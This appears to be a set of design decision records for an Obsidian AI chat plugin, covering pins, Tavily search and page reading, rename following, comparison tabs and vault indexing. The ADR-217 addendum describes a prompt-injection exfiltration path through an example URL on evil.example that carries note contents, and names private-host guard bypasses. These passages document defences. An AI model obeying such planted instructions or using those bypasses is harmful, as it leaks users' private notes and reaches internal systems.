**Verified** in Chromium with the real `PinController` and `styles.css` in a 340px panel: collapsed, the first message sits below the strip (strip bottom 94px, message top 104px); expanded, the overlay is 45% of the chat and the code scrolls inside it with its normal header and no pin of its own; ↗ collapses the pin and flashes the passage below the strip. **Not verified in Obsidian** (a real Mermaid render, a real chart processor, the phone) — the user's pass.

**Guards.** `tests/pins.test.ts` (18): limits refused with reasons and never truncated, a second press not a second pin, excerpts per kind, `normalizePins` dropping malformed and keeping over-limit, pins surviving `spliceExchange` and `keepCandidate`, eviction protection. `tests/pinSources.test.ts` (11): the builders, Copy = Pin for code, diagram, table and chart, and no pin without `onPin`, in a note's chart, on a failed chart or twice. `tests/pinOverlay.test.ts` (15) on the real view: absent / collapsed / cycling / the collapsed controls / unpin / following the conversation / view state not written / pinning from the selection strip and from a code block / the limit's Notice with its number / a streaming answer / ↗ to a gone message / ↗ collapsing and flashing / a fork not inheriting pins. `tests/chatScroll.test.ts` (+4): the jump clear of a collapsed, expanded and hidden pin.

**Deferred:** D-53 (pins in an archived note), D-54 (a fork inheriting pins), D-55 (a pin as prompt context).

**Addendum — review fixes (2026-09-25).** A four-ring review (correctness · clarity · performance · security & stability) of the merged feature found four things worth fixing before release:

1. **A fence the code cannot close.** `codeBlockSource` and `diagramSource` wrapped every block in a fixed three-backtick fence, so code that itself contained a ``` line — a Markdown example — closed it early, and both the pin and its Copy came out broken. The pre-existing Copy bug became a *stored* one once pins snapshot it. `fenceFor` now makes the fence one backtick longer than the longest run inside, never fewer than three (CommonMark).
2. **A table cell renders as what it showed.** `tableMarkdown` wrote each cell's visible text back as Markdown unescaped, so a cell showing `<div>` or `*x*` as text came back as an element or as emphasis — in the pin, and wherever the copy was pasted: the boundary principle 1 is about, in miniature. `cellText` now backslash-escapes every character Markdown, HTML or Obsidian (`==`, `~~`, `$`) would read as syntax. `pinExcerpt` reads such a header back as text and splits only on unescaped pipes.
3. **A failed render is no longer silent** (principle 2). `renderBody` had no rejection handler, so a renderer failure was an unhandled rejection and an empty pin. It now logs `[Pythia] pin render failed:` through `describeErrorForLog` and shows the snapshot as plain text.
4. **↗ is tested for every block kind** — code, diagram, chart, table — and for a block no longer in its answer (the jump falls back to the message, nothing flashes). It worked; it was unguarded.

Deliberately not changed from the same review: the open/closed state shared across conversations, the chart title read by regex in `pinExcerpt`, the parallel-array lookup in `findSource`, and one `MarkdownRenderer` child per pin render left on the view until it closes — all low, recorded in engineering-review #382.

**Second addendum — the four low findings (2026-09-25).** Fixed after all, with two product decisions from the user:

1. **Open/closed is per conversation, for the session** (user's decision). One flag served every conversation, so opening A's pin opened B's. It is now a set of conversation ids beside the shown-pin map: returning to A finds it as left; a new conversation starts collapsed; nothing is written, so a reload starts collapsed.
2. **Pinning something new leaves the strip as it was** (user's decision — today's behaviour, now guarded by a test). The new pin becomes the one shown; the strip does not open over the answer being read.
3. **A chart pin is named by the card's own rule.** `pinExcerpt` read the title with a regex and cut it at an escaped quote. The card's `headLabel` moved to `services/chartSpec.ts` as `chartLabel` — title, else the kind of chart — and both the card and the strip read it through `parseChartBlock`. One rule for one fact; an untitled chart's strip is no longer empty.
4. **↗'s finders are a `Record<Exclude<PinKind, "text">, …>`**, not two parallel lists matched by `indexOf`: a new kind is now a compile error instead of a runtime `undefined`.
5. **Each pin body is owned by one child `Component`**, added to the view and removed — which unloads it — on the next render and when the strip hides. Rendering straight into the view had left one child per render until the view closed.

Four of the new tests fail on the previous code (per-conversation state, the quoted title, the untitled chart, the released components); the Record is enforced by the compiler.

### ADR-217 — Tavily: search filters and `read_url`

**Status:** Active · 2026-09-25

**Context.** Pythia used one Tavily endpoint (`/search`) with fixed parameters, and the model could pass only a query. Two gaps came out of a comparison with Tavily's API. (1) A question about this week's news or one named site could only be steered through the query's wording. Tavily has `topic`, `time_range` and `include_domains` / `exclude_domains` for exactly this. (2) A link the user pasted could not be read. The model searched for the page instead and answered from a 500-character snippet, when `/extract` returns the page itself. The user chose these two out of the full gap list. The rest are D-56 and D-57.

**Decision.**
- **Filters are the model's choice, optional and off by default.** `web_search` gains `topic` (`general|news|finance`), `time_range` (`day|week|month|year`), `include_domains` and `exclude_domains` (at most 10 each). They are sent only when set. `topic: "general"` is dropped because it is Tavily's default, and keeping it would make an unfiltered search read as filtered.
- **One validator at the boundary**, `services/tavilyArgs.ts`, which follows the `parseChartSpec` pattern (principle 1). Every rejection names the field and the value. Domains are normalised through `webDomain` (the same function the sources row dedupes by) and must be a real hostname. The args object is built fresh, so a stray `search_depth` or `api_key` from the model never reaches the request body.
- **A filtered search that finds nothing says which filters it used and is never retried behind the model's back.** A silent second search would spend a second credit nobody sees (principle 2). The message tells the model to search again without the filters, which it can do in the same turn.
- **`read_url` is its own tool, not a `web_search` mode.** "I have the address" and "find me pages" are different questions, and a mode flag would make every search call carry a URL field. It sits behind the **same research gate** as `web_search`. It is the same third party and the same opt-in, and the README's privacy table now says URLs are sent too.
- **A private or local address is refused before any request.** That covers localhost, RFC 1918, link-local (including the cloud metadata address), CGNAT, IPv6 ULA and link-local, `.local` / `.internal` / `.lan`, and single-label intranet names. Tavily fetches from its own servers, so such a page could never be read, but sending the URL would still hand an intranet address to a third party. The error tells the model to ask for the page's text instead.
- **The page is capped at 8 000 characters, and the cap is named** in the result (`the first 8000 of N characters are shown`). A model that is not told assumes it read the whole page. A failed read (`failed_results`) or empty text is an `Error:` naming the reason, never an empty success.
- **The page joins the sources row with no new plumbing.** The extract result uses the search result's `### 1. <domain> / URL:` header, so `parseWebSourcesFromResult` picks it up.
- **A pasted link auto-arms** like a time cue does (`containsWebUrl`, ADR-099). `shouldAutoArmSearch`'s input is renamed `timeSensitive` → `wantsWeb`, so it stays one rule with one input.
- **One HTTP path.** `WebSearchService.post` holds the bearer header and the 401/403 · 429 · other classification for both endpoints. `max_results` is clamped to 20 (Tavily's ceiling; the setting had no upper bound).
- The status chip names the filters (`Searching the web: "q" · news · past week`), using the same `describeSearchFilters` builder as the no-results message, with localised words.

**Rejected.**
- *Automatic retry without filters* (a hidden credit, see above).
- *`include_raw_content` on search* (every result becomes a page, and one search could fill the context window; `read_url` reads one page, on purpose).
- *`auto_parameters` and `search_depth: "advanced"`* (either can double the credit cost without anyone choosing it; D-57).
- *`/research`* (asynchronous, needs polling, and brings its own citation formats, which clash with ADR-077's `⟦cite:web⟧` contract; D-56).
- *`/crawl` and `/map`* (batch jobs, not chat actions; D-56).
- *Gating `read_url` on nothing* (it is an outbound call, so the opt-in is the point).

**Consequence.** A research turn can ask for "news from the past week on ecb.europa.eu", and "summarise this link" reads the page. No setting is added. The model decides per call, and the user's controls stay the globe and auto-arm.

**Not verified.** No request was made to Tavily from this environment. The request shapes are tested against a mocked `requestUrl`, and the parameter names and the 20-result ceiling come from Tavily's own `langchain-tavily` wrapper, because docs.tavily.com could not be reached. Check them against the API reference, or with one real call per endpoint, before release.

**Guards.** `tests/tavilyArgs.test.ts`: every enum accepted and refused by name; domain normalisation, dedupe and cap; unknown keys dropped; a table of private addresses refused, and their public neighbours allowed. `tests/webSearch.test.ts`: filters only when set; the filtered no-results message and no retry; the clamp; extract's body, header, cut notice, failure reasons and the shared status classes; the page round-trips into the sources row. `tests/ToolHandler.test.ts`: `read_url` gated exactly like `web_search`, a bad filter refused before the service, a private URL refused before any request. `tests/webSearchHeuristics.test.ts`: `containsWebUrl`.

**Deferred:** D-56 (crawl · map · research), D-57 (advanced depth · auto-parameters · raw content on search).

**Addendum — review fixes (2026-09-25).** A four-ring review of the change found one high, two medium and three low findings. All six are fixed:

1. **`read_url` could be used to exfiltrate data (high).** A page the model had read, a search snippet or an attached note could tell it to read `https://evil.example/log?d=<the note>`. Tavily would fetch that URL and the attacker's server would log the query string. Before this ADR, nothing outbound went anywhere but Tavily; `read_url` made the destination the model's choice. **`read_url` now reads only a link Pythia can vouch for, exactly as written** (`WebReadScope`, `services/webReadScope.ts`): a link in a user message of this conversation, or one a `web_search` / `read_url` result returned during this answer. The match is exact after normalisation (parsed, fragment dropped, trailing punctuation cut), so a URL the model extends with data is not on the list. That is the whole defence. **An attached note is not a source.** A note is the content an exfiltration would carry, and a link written into it cannot be told apart from one planted there; that was the user's decision. The guard **fails closed**: `ToolHandler.execute` refuses `read_url` without a scope, so a new caller cannot leave it open. The send path and each comparison candidate build their own scope. *What remains:* a planted page could list several static links and have the model choose among them, leaking a few bits per read. The per-answer cap below keeps that to a handful.
2. **A URL carrying `user:password@` was forwarded (medium).** It is now refused, without echoing the credential into the error. It is refused rather than stripped, because the page behind it is one the user reaches as themselves.
3. **The private-host guard could be bypassed (medium-low)** by a trailing dot (`localhost.`, `nas.local.`) and by an IPv4-mapped IPv6 address (`[::ffff:127.0.0.1]`, which the URL parser writes as `[::ffff:7f00:1]`). The trailing dot is now stripped, and a mapped address is judged as the IPv4 address it maps to (`isPrivateIPv4`, one list of ranges).
4. **The auto-arm composition had no test.** `wantsWeb(text, year)` moved into `services/sendPolicy.ts`, and the view calls it.
5. **Page reads per answer are capped at 5** (`MAX_READS_PER_TURN`). An admitted read counts whether or not the page loads; a refused one costs nothing. Without the cap, 25 tool rounds × 8 000 chars could put about 200 000 chars into one answer.
6. **One site is named, several are counted** in the filter description (`excluding ecb.europa.eu`, `excluding 3 sites`), so no locale needs a singular form. Before, the chip read `excluding 2`.

Left as it is: `search(string | SearchArgs)`, whose string form only the older tests use.

**Guards.** `tests/webReadScope.test.ts`: the exfiltration URL refused; a user link admitted under any spelling; assistant text not a source; a result's link admitted only after it is returned; the cap, and refusals not spending it. `tests/ToolHandler.test.ts`: fail closed without a scope; a data-carrying URL refused before any request. `tests/tavilyArgs.test.ts`: a credential refused and not echoed; trailing dot and mapped IPv6 addresses refused, a mapped public address allowed. `tests/sendPolicy.test.ts`: `wantsWeb`. The three validator bypasses were each confirmed against the previous code with a probe before the fix.

### ADR-218 — A note an answer wrote stays one tap away, wherever it moves

**Status:** Active · 2026-09-25

**Context.** A user asked Pythia to write a note, and it did, but the name in the answer could not be clicked. Tracing it found four separate causes and one shared root:
1. The model got back `Note written: Out/X.md` and wrote the name as plain text. Nothing asked it for a link.
2. A `[[link]]` in the conversation had no click handler: Pythia renders the markdown itself, and only drew an icon on such links (ADR-212).
3. The one clickable surface, the "✓ Created [[X]]" chip, lived only in the DOM. It disappeared with the next render, a conversation switch or a restart.
4. That chip opened the note by **name** through `openLinkText`. That opens the wrong note when two share a name, and creates an empty note when none does.

The user then asked what happens when the note is renamed. The answer was that nothing follows it. Obsidian rewrites `[[links]]` inside vault notes, but conversations live in `data.json`. An attached note silently left the context, a cited source said "not found", and the next Save wrote a duplicate at the old path. **The shared root:** Pythia stored vault paths and never updated or re-resolved them.

**Decision.**
- **The tool result hands the model the link** (`noteWriteResult`, `services/noteWrites.ts`): `Note written: <path>`, then "write it as the link `[[Out/X|X]]`". The full path makes the link resolve to this note when two share a name; the alias makes it read like one. The existing "Note written" line is kept, so the model's contract is unchanged.
- **One click handler for `[[links]]` in the conversation** (`onNoteLinkClick`, registered once on the chat container). A link that resolves opens, in a new tab on ⌘/Ctrl-click. A link that does not is stopped and announced ("X was renamed or deleted"). **Never `openLinkText` on a name that may not resolve**, because that creates the note.
- **The chip is permanent** (the user's choice over a new `Saved:` row). A confirmed write is recorded on the answer as `Message.noteWrites: { path, action }[]`, validated on load (`normalizeNoteWrites`), and redrawn from the message on every render (`paintNoteWrites`). The path is **read from the tool result**, not from the call's arguments, because only the result knows the path the vault actually used. The live chip and the persisted one are the same function (`fillNoteWriteChip`) and open by exact path (`openNotePath`).
- **A rename or move is followed** (`renameVaultPath`, `services/renameVaultPath.ts`). Every stored vault path is listed there and nowhere else: `contextNotes`, `templateId`, `summaryNote`, `savedNotePath`, `outputFolder`, `pendingRewrite`, `pendingTemplate`, and on each message `attachedNotes`, `templateId`, `rewriteTarget`, `noteWrites`, vault `sources` (with their title when it was the old name), plus comparison candidates.
  - A folder rename moves everything under it and nothing beside it: `Q3` does not match `Q3 archive`.
  - It **mutates in place**, so a chip already on screen opens the new path without a re-render.
  - It is **idempotent**, which makes it safe when a folder rename also reports each file inside it.
  - It returns only the ids it changed. `ConversationStore.followRename` marks those dirty and schedules the usual debounced write, **without touching `updatedAt`**: a rename is not activity, and bumping it would reorder the list.
  - The vault watcher calls it at once, not with the index's two-second flush, so a tap right after a rename does not hit the old path.
- **The text of a message is never rewritten** (the user's choice). A `[[link]]` in what was said is history, and the model sees it on the next turn. Rewriting it would change that history, and could point at the wrong note when two share a name. An old link that no longer resolves says so when tapped. Recorded as D-58.

**Rejected.** A `Saved:` row under the answer (the user preferred the chip, which is already what a write looks like). Resolving by basename at tap time instead of following renames (ambiguous with two notes of one name, and wrong for context notes, which are read without a tap). Rewriting links in message text (D-58).

**Side change.** `sidebar.ts` sat one line under its ceiling. The long-message toggle moved out unchanged to `ui/bubbleToggle.ts`, and the ceiling drops from 1499 to 1489 (ADR-097's ratchet).

**Not verified in Obsidian.** Whether Obsidian also handles a click on an `a.internal-link` inside a plugin view was not measured. The handler stops propagation, so a delegated handler above it cannot open the note a second time, but a listener bound directly to the link would. Check with one tap in the app: one tab should open.

**Guards.**
- `tests/noteWrites.test.ts`: the result round-trips for every action; errors and other tools record nothing; load validation.
- `tests/renameVaultPath.test.ts`: every field; the folder prefix; text and web sources untouched; titles; idempotent; no field created; in place.
- `tests/ConversationStore.test.ts`: only the changed conversations become dirty, and `updatedAt` stays.
- `tests/vaultWatcher.test.ts`: a rename reaches the store at once, including a folder.
- `tests/noteLinks.test.ts`: opens by path; never creates; ⌘-click opens a new tab; external links are left alone; the chip opens the note where it is now.
- `tests/toolCallNoteWrites.test.ts`: a confirmed write is recorded with the vault's path; a declined one is not.
- `tests/persistenceSanitize.test.ts`: `noteWrites` is validated on load.

**Addendum — review fixes (2026-09-25).** A four-ring review of the merged change found seven things. All are fixed:

1. **A rename burst was one scan per event (performance).** A folder rename is reported for the folder and, as far as we know, for every file inside it; each event scanned every conversation. **`RenameFollower`** (`services/renameFollower.ts`, behind a host seam like ADR-205) queues the events and applies the burst on the next tick. `compileRenames` (`services/renameVaultPath.ts`) turns the burst into one mover:
   - it drops the file pairs a folder pair already implies (`essentialRenames`);
   - independent pairs are found by one map lookup per folder level, after an allocation-free reject on the top-level folder;
   - a chain or a swap through a temporary name is applied in the order reported, which is correct by construction.

   **Measured** (`scripts/bench-rename.mjs`, Node, 5 000 conversations × 30 messages, a folder of 500 notes):

   | Case | Before | After |
   |---|---|---|
   | The whole folder burst | 12.0 s (one scan per event) | **39 ms** (one scan) |
   | One note renamed | — | ~23 ms |

   A phone is several times slower; the ratio holds.
2. **Settings paths did not follow (correctness).** Nine settings hold vault paths: the templates, conversations, scratch, archive and glossary folders, the inbox and glossary notes, the vault-context folders, and **`promptOptimizerTemplateId`**, which the review itself missed and the new guard found (item 5). `renameSettingsPaths` follows them. A typed value is compared without space or trailing slashes, and an empty value (default or none) is never touched. A change saves the settings, which also updates the services that read them (`saveSettings`), and invalidates the glossary cache. **Trade-off:** `conversationsFolder`, `scratchFolder` and `vaultContextFolders` are part of the index scope, so following a rename there rebuilds the vault index. Not following it silently dropped the folder from the index, which was worse.
3. **A sync could undo a rename (stability).** Another device's copy, written before it knew of the rename, could win the merge with the old paths, and no second rename event would come to fix it.
   - **A rename log in data.json** (`renameLog`, the last 100 entries). It is written with every save, validated on load (`normalizeRenameLog`), and **merged as a union** on a reload from disk (`mergeRenameLogs`), so neither device's entries are lost to the other's write.
   - **It is replayed after every load:** at startup once the layout is ready, and after every reload from disk.
   - **The guard is per entry:** an entry is replayed only when nothing exists at its old path, and a path moves only to a place that exists. That is exactly a stale copy. It never fires when the user has since made a new note at the old path, which a plain replay would have moved.
   - Replay is idempotent. The other device replays the same log and puts itself right.
   - Its cost is one scan per load, about 40 ms at the corpus above.
4. **A note-only turn lost its record (correctness).** An answer whose only output was the write, one the user stopped, and one whose stream failed after the write all dropped the message, and with it `noteWrites`. The note existed and its chip vanished on the next render. Such a turn is now kept, with the text `Wrote [[Out/X|X]].` (`writesOnlyContent`): a provider rejects an empty assistant message, and the model should know on the next turn that the note exists. The failure path commits it through `ToolCallController.writesOnlyMessage`.
5. **The rules had no guard (principle 3).**
   - `tests/pathFields.test.ts` classifies **every field** of `Conversation`, `Message`, `PendingTemplate`, `RewriteTarget`, `NoteWrite`, `Comparison`, `ComparisonCandidate` and `PythiaSettings` in a `Record<keyof T, Kind>`. **A new field fails to compile until it is classified.** The test then fills every field classified as a path with an old path, renames, and requires that nothing still names the old folder except what was said. It also requires the renamer's settings key lists to equal the classified ones.
   - `tests/noteOpenRule.test.ts` fails on a new `openLinkText(` call outside `ui/noteLinks.ts` and `ui/GlossaryController.ts`.
6. **The chip carried `[[ ]]` (consistency).** It is permanent now, and ADR-193/212 bans brackets on vault references. It reads `✓ Created Plan`, with the vault-note icon before the name.
7. **A `[[path|name]]` link broke a table cell.** The tool result now tells the model to escape the bar inside a table.

**Side change.** `sidebar.ts` had no room for fix 4. The post-commit title and chapter-name generation moved out unchanged into `ui/postCommitNaming.ts`, and the ceiling drops from 1489 to 1465.

**Still assumed, not measured:** that Obsidian reports a folder rename once per file inside it. The batch is correct either way; the benchmark says what it saves if so.

**Guards added.** `tests/renameVaultPath.test.ts`:
- essential pairs;
- a swap and a chain in order;
- the fast path agrees with the sequential one on 50 random independent batches;
- `accept`;
- the settings.

`tests/renameFollower.test.ts`:
- a burst is one flush;
- the settings;
- nothing logged when nothing changed;
- the cap;
- the replay guard (old path taken, target missing, a chain in time order, idempotent);
- log validation and merge.

`tests/pathFields.test.ts` and `tests/noteOpenRule.test.ts` as above.

`tests/toolCallNoteWrites.test.ts`: the writes-only text, and the message kept on failure. `tests/pluginDataStore.test.ts`: the log is written. `tests/ConversationStore.test.ts`: `markChanged` does not touch `updatedAt`.

### ADR-219 — A kept comparison keeps its tabs

**Status:** Active · 2026-09-25 · **revises ADR-160** (Keep → forks)

**Context.** Model comparison (ADR-160) runs the last prompt on several models, one tab per answer. **Keep** appended the chosen answer and turned every other answer into a **fork**, a separate conversation branched from the kept message. The user found that those answers did not surface: a fork is listed under the navigator's Forks and in the conversation panel, but nothing at the answer itself says the others exist, so after Keep the comparison had effectively vanished. What they want: **the tabs stay, and one tab is the one that belongs to the conversation.**

**Decision.**
- **Keep stores the other answers on the kept one:** `Message.alternatives: ComparisonCandidate[]`, in the card's order. `keepCandidate` no longer produces forks; `ForkSpec`, `forkNameFor` and `ConversationService.createComparisonFork` are removed.
- **The tabs are drawn where the answer is:** `AnswerTabsController`, owned by `ComparisonController`, paints the card's own strip (`.p-compare-tabs`, `pb-tab`) above the answer. The kept tab comes first, marked with a check and `aria-current`. Another tab shows that answer in place, with its text, code controls, citations, sources, favorites and merge links (painted by the candidate's id). It hides what belongs to the kept answer (its sources row, ✓ chips and the truncation and rewrite cards). Which tab is on screen is session state per answer, never written.
- **Only the kept answer is history.** `alternatives` never reach a model: every provider maps history to `{ role, content }`, and a test sends a conversation with a sentinel tab and requires it absent from the request. Search, the archive note and a saved note read `content` too (D-59).
- **"Use this answer"** switches which tab the conversation holds, **only while it is the last answer** and no comparison is pending (`canSwitchAlternative` / `switchAlternative`): the same rule as Retry (ADR-162), because a later turn was built on the kept answer. Each answer keeps its own id through a switch, so a favorite, merge link or pin stays with its text; the tab order stays stable (the demoted answer takes the chosen one's place). A message records no provider, so the demoted answer's provider comes from the catalog by model, and the conversation's otherwise.
- **Tabs only, no fork from a tab** (user decision, D-60). **Old comparison forks stay forks** (user decision): they are ordinary conversations, and no migration touches them.
- **A candidate carries `cost` and `noteWrites`.** Starting a comparison turned the original answer into candidate 0 and silently dropped both, so keeping or cancelling lost the price snapshot and the ✓ chip. Both now round-trip.
- **A second comparison on an answer that already has tabs** brings them back as candidates (`startComparison`), so keeping afterwards keeps every answer as a tab. Discard puts the answer back with its **earlier** tabs only (`Comparison.priorAlternativeIds`), never with the runs the discarded comparison added.
- **Validated on load** (`normalizeAlternatives`, principle 1): a tab needs an id, a model and text; a malformed cost or note-write list is dropped; a user turn never keeps tabs.
- **Rename-safe** (ADR-218): `renameVaultPaths` walks every alternative's `templateId`, vault sources and note writes. `tests/pathFields.test.ts` refused to compile until the new fields were classified, which is how this was not forgotten.

**Side change.** `sidebar.ts` had no room: `scrollToTop` moved into `ChatScroll.toTop()`, and the ceiling drops from 1465 to 1463.

**Guards.**
- `tests/comparison.test.ts`: keep stores alternatives and forks nothing; favorites and merges stay; switch swaps and keeps ids and order; switch is refused off the last answer, on an unknown tab, while a comparison is pending, and without tabs; cost and note writes survive start → keep and start → cancel.
- `tests/answerTabs.test.ts`: no strip without tabs; the kept tab is first and marked; another tab shows its answer and hides the kept answer's cards; "Use this answer" only on the last answer and not while streaming; switching saves and re-renders; the tab on screen survives a re-render.
- `tests/OpenAIProvider.test.ts`: a tab never reaches the request.
- `tests/viewRender.test.ts`: the real view keeps the tabs and creates no fork.
- `tests/persistenceSanitize.test.ts`: `normalizeAlternatives`.
- `tests/pathFields.test.ts`: tabs follow a rename.

### ADR-220 — The note being written stays out of the index until it is left

**Status:** Active · 2026-09-26

**Context.** On the iPhone, Obsidian reloaded itself while a note was being edited. A day with vault context switched off had no reloads, which pointed at the vault index. Reading the path an edit takes found three things stacked on each other:

1. **Every autosave is a `modify`,** so the note being typed in was a change to the index every couple of seconds.
2. **The watcher's flush was not a quiet window.** Obsidian's `debounce` without `resetTimer` fires its timeout after the *first* call and ignores the ones after it. A note typed in for a minute was flushed about thirty times, not once.
3. **Every flush rewrote the whole index.** ADR-122 made a batch cost one write rather than one per note, but each write still serializes every row — about 19 MB at the 5 000-note cap. On a phone the embed runs next to the editor, often on the UI thread (ADR-126), with the model resident (+370–400 MB, ADR-200). A fresh 19 MB buffer every two seconds on top of that is what reached the kill line.

**Decision.**
- **The note being written is held back** (`VaultChangeBatch.take(hold)`, `registerVaultWatcher`'s `activePath`). A flush hands every other change to the index and keeps that note's edit. It reaches the index when the writer **leaves it** (`file-open`: the old note goes at once, and the new one becomes the held note), or after **`VAULT_HOLD_IDLE_MS` = 30 s** without a save of it. That clock restarts with every save of the held note, so it cannot run out mid-sentence. **A delete is never held:** a note that is gone must leave the index now.
- **Both windows are real quiet windows** (`resetTimer: true`): the 2 s flush and the 30 s hold.
- **Edit batches share one write window** (`VaultIndexService.persistEdits`). The first batch after a quiet spell writes at once, as before. A batch inside `MIN_PERSIST_INTERVAL_MS` (30 s, the build's own floor from ADR-182) stays in memory, and one trailing write, enqueued on the op chain, carries every batch in the window. `clear()` drops a held write. `flushPendingWrites()` writes it at unload (`VaultRagService.dispose`).

**What it costs.** A note left open and unedited for less than 30 s is not yet findable by its newest text; its previous vectors still answer. An app killed inside the write window loses those notes' new vectors. Their old rows stay, their content hash no longer matches, and the next edit of each re-embeds it. Both are the price of not doing the work while someone types, and both are bounded.

**Not done.** A phone that embeds no vault notes at all and leaves them to the desktop ("read-mostly") would take the rest of the load off the phone, but only if the desktop reconciles notes that changed while it was closed. Today a complete index is served as-is and relies on `modify` events it may never see for a file iCloud delivered before launch. Deferred as D-61. D-35's append-only index remains the real fix for the write size.

**Tests.** `tests/vaultWatcher.test.ts`: `take(hold)` keeps only the held edit, never a delete; both debouncers reset; a pause flushes every note but the one being written; repeated saves of it reach nothing; its quiet clock restarts on each of its saves and not on other notes'; idle releases it; leaving it sends it at once and holds the newly opened note; teardown cancels both clocks. The fake `debounce` now records each debouncer by its timeout, so the two can be told apart. `tests/VaultIndexService.test.ts`: the first batch writes at once; three batches in the window are one trailing write carrying the latest state; `flushPendingWrites` writes now and leaves the timer nothing; nothing held writes nothing; a batch after the window writes at once; `clear` drops a held write. Reverting either change fails these tests (checked by hand).

### ADR-221 — A desktop keeps the vault index; a phone holds it

**Status:** Active · 2026-09-26

**Context.** ADR-220 took the note being written out of the index. Two gaps were left behind it, both found while scoping D-61.

1. **Nothing caught up on what changed while Pythia was closed.** The watcher sees only events while Pythia runs, and `decideBuild` never rescans a complete index. A note edited on the phone, a note iCloud delivered before launch, or a note deleted elsewhere kept its old vectors until it was edited on this device. A desktop on a Worker backend caught up by accident: its first send of a session ran a full incremental sync. A desktop on the UI-thread fallback served the file as it was, and D-38 says the reporter's M2 Air runs exactly that.
2. **Both devices rewrote one synced file.** Each loads the index once per session and writes the whole of it. The phone's write of its edit was then overwritten by the desktop's next write from its older in-memory copy, and the other way round: the last writer won, and each write was the ~19 MB file the phone can least afford.

**Decision.**
- **A desktop catches up once per launch** (`services/embedding/vaultCatchUp.ts`, `catchUpIndex`; `VaultRagService.catchUp`; `EmbeddingHub.catchUpVaultIndex`). It starts `CATCH_UP_DELAY_MS` (10 s) after the workspace is up, and only where an index file exists: starting one nobody asked for is not a catch-up. It reads the index **without making it queryable** (`VaultIndexService.loadPersisted`). If the index is complete under today's scope, it runs the incremental sync, which leaves it ready. An unfinished index marked ready here would have stopped the next send from resuming its build; review caught that before commit. Every in-scope note is read and hashed, only the ones whose content moved are embedded, deleted ones drop out, and the file is written only if something changed. When nothing did, the model is never loaded. It runs at the UI-thread cadence whatever the backend (`CATCH_UP_THROTTLE`), because nothing is waiting on it. An incomplete or re-scoped index is left to a full build. It obeys an automatic build's brakes (`shouldCatchUp` in `buildDecision.ts`): never on a phone, never twice a session, never during a build, never past the crash-loop pause, never after a failed load. It runs under the build guard, and out of memory keeps its marker, as in ADR-199. It is silent: the provider is made with `silent`, and the status line shows it as a build.
- **The index records its keeper** (`IndexMeta.keeper`: `"desktop" | "mobile"`, validated by `readKeeper`). Every write signs it with the writing device's kind (`VaultIndexService` option `device`). The field is optional and needs no format version: a file without it reads as "unknown", which is the behaviour before this ADR.
- **A phone does not rewrite a desktop's index** (`VaultIndexService.writesEdits`). It still applies its own edits **in memory**, so its answers see them for the rest of the session, but it writes nothing. The desktop re-embeds those notes when their change reaches it: through the watcher while it runs, or through the catch-up at its next launch. A phone keeps writing an index it built itself, or one nobody signed. A full build on a phone (a rebuild, a scope change) signs the file `mobile` until the desktop writes it again.

**Why not the D-61 shape (a phone that embeds nothing).** It would have made a phone's answers blind to what was just written on it until the desktop ran. Embedding in memory costs one note on leaving it (ADR-220). The whole-file write was the expensive half, and that is what goes.

**What it costs.** A phone's in-memory edits are gone at its next launch. Until the desktop has caught up and synced the file back, those notes answer from their previous vectors. A phone still sees the desktop's newer file only at its next launch, as before: it reads the index once per session.

**Tests.** `tests/vaultCatchUp.test.ts`: only the changed note is embedded; a note deleted elsewhere drops; nothing changed means no model use and no write; an unfinished or re-scoped index is left alone, the guard untouched, and the index **not** marked ready; the guard brackets the sync; an ordinary failure closes it and out of memory does not; `VaultRagService.catchUp` embeds what changed before anyone asks, leaves the index ready, runs once a session, and never runs on a phone. `tests/buildDecision.test.ts`: `shouldCatchUp` as a table. `tests/VaultIndexService.test.ts`: every write is signed; a phone on a desktop's index applies an edit in memory (retrieval finds it) and writes nothing, not even at unload; a phone writes an index it signed or one nobody signed; a desktop writes whoever signed. `tests/embeddingIndex.test.ts`: the keeper round-trips through `deserializeIndex` and `peekIndexMeta`, a file without one reads as unknown, and a forged value is dropped. `tests/embeddingHub.test.ts`: the catch-up never runs on a phone (not even the store read), never on a vault with no index, and shows no first-run notice. Removing the phone rule or the mobile guard fails these tests (checked by hand).

**Also.** The scope signature moved to `indexScope.ts` as the pure `scopeSignature(settings, family)`. It is a rule, and `VaultRagService` needed the lines to stay under its 600-line budget.

**Addendum — the phone can see, and end, a desktop's keeping (2026-09-26).** The ADR left one case silent: a phone whose index is signed by a desktop that is no longer used. The phone never writes its edits, so its index stays at the desktop's last state, and nothing said so.
- **The status row says it** (`isKeptByDesktop`, `describeVaultIndexStatus`). On a phone, a ready, partial or outdated index signed `desktop` adds a note to the detail line: kept by your desktop, last written `<date>`; edits made here reach it when the desktop runs; if that desktop is no longer used, Build now takes the index over. The date is `formatDate` of the new header field **`writtenAt`** (epoch ms, stamped on every write with the keeper, validated by `readWrittenAt`). A file without it gets the same note without the date.
- **Build now is live for it** (`buildNowEnabled`). "Ready" alone greys the button out.
- **Build now actually takes over.** Two things stood in the way, both found while wiring the hint. First, on a UI-thread backend, a refresh hydrated a complete index and returned without syncing, even when forced, so Build now on a phone did nothing. It now returns only when not forced; the only forced callers are Build now and Rebuild, and Rebuild has already cleared the index by then. Second, a full sync that changed nothing wrote nothing, so the file stayed signed `desktop`. A sync now also writes when the file was signed by the other kind of device. That is how a device takes an index over (a phone's Build now, a desktop's catch-up); an unchanged index it already signed still writes nothing.
- **Not Rebuild index.** Rebuild would re-embed every note on the phone, which is the load this ADR removes. Build now embeds only the notes whose content moved.

**Tests.** `tests/indexStatus.test.ts`: the note with its date, without one, never on a desktop or a phone-kept or unsigned index, only for an index there is; Build now enabled for it. `tests/embeddingIndex.test.ts`: `writtenAt` round-trips through both readers and keeps only a positive finite number. `tests/VaultIndexService.test.ts`: every write carries its time; an unchanged full sync by the other kind of device writes once and signs, then writes nothing again. `tests/vaultCatchUp.test.ts`: a phone reports the desktop as keeper, and Build now embeds what moved and re-signs the file. Removing either takeover fix fails the last two (checked by hand).

### ADR-222 — The vault index keeps a journal of its edits

**Status:** Active · 2026-09-26

**Context.** D-35: the index was one serialized array, so every write rewrote all of it, about 19 MB at the 5 000-note cap. ADR-220 spaced edit writes 30 s apart and ADR-221 took the phone out of writing. The size of each write stayed the same, and so did the cost of every one of them: a 19 MB allocation, a 19 MB write and a 19 MB sync event on every device, for one edited note. It was also the precondition for moving the engine into Schreibstube.

**Decision.**
